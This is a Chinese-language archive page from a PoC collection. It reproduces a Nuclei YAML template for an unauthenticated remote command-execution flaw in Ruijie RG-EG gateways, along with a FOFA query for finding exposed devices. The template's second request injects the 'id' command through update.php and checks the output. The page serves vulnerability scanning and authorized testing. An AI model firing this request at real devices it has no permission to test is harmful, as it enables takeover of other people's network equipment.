---
title: 'ruijie-rg-eg-web-mis-rce: Ruijie RG-EG - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie rg eg web mis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml
biupoc_url: https://poc.biu.life/ti/5qkTnB_qDPdp8VpDFaiOG_iwu97IucodfG3Oef2dYyspW24R2jLSoodk8EVVXmj83ML9JSHh69abdyiVRrDnkVNOO9aTG5YqTfmp1RrgsLNem9E
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10002
- https://www.sentinelone.com/vulnerability-database/cve-2023-34644/
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://www.exploit-db.com/exploits/51727
---

# ruijie-rg-eg-web-mis-rce: Ruijie RG-EG - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5qkTnB_qDPdp8VpDFaiOG_iwu97IucodfG3Oef2dYyspW24R2jLSoodk8EVVXmj83ML9JSHh69abdyiVRrDnkVNOO9aTG5YqTfmp1RrgsLNem9E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie rg eg web mis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie RG-EG easy gateway WEB management system front-end RCE has a command execution vulnerability. An attacker without identity authentication can execute arbitrary commands to control server permissions.

## PoC

```yaml
id: ruijie-rg-eg-web-mis-rce

info:
  name: Ruijie RG-EG - Remote Code Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    Ruijie RG-EG easy gateway WEB management system front-end RCE has a command execution vulnerability. An attacker without identity authentication can execute arbitrary commands to control server permissions.
  reference:
    - https://github.com/xinyisleep/pocscan/blob/main/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7_EG%E6%98%93%E7%BD%91%E5%85%B3_WEB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_%E5%89%8D%E5%8F%B0RCE.py
  classification:
    cwe-id: CWE-77
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="请输入您的RG-EG易网关的用户名和密码"
  tags: ruijie,router,iot,rce,vuln
flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains(body, "ruijie")'
        condition: and

  - method: GET
    path:
      - "{{BaseURL}}/update.php?jungle=id"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'regex("uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)", body)'
        condition: and
# digest: 4a0a004730450220550ef8db3aeb918e2b592f04f51353a7d406d96b7b77382ac619f23902c1f15a0221009dcd6506352cb4a3241f0bbec250e2e6dd3d008ebba1442fe20d1bd01fe519f7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-rg-eg-web-mis-rce-ruijie-rg-eg-remote-code-execution.yaml`](../../pocs/2025/2025_ruijie-rg-eg-web-mis-rce-ruijie-rg-eg-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10002
- https://www.sentinelone.com/vulnerability-database/cve-2023-34644/
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://www.exploit-db.com/exploits/51727
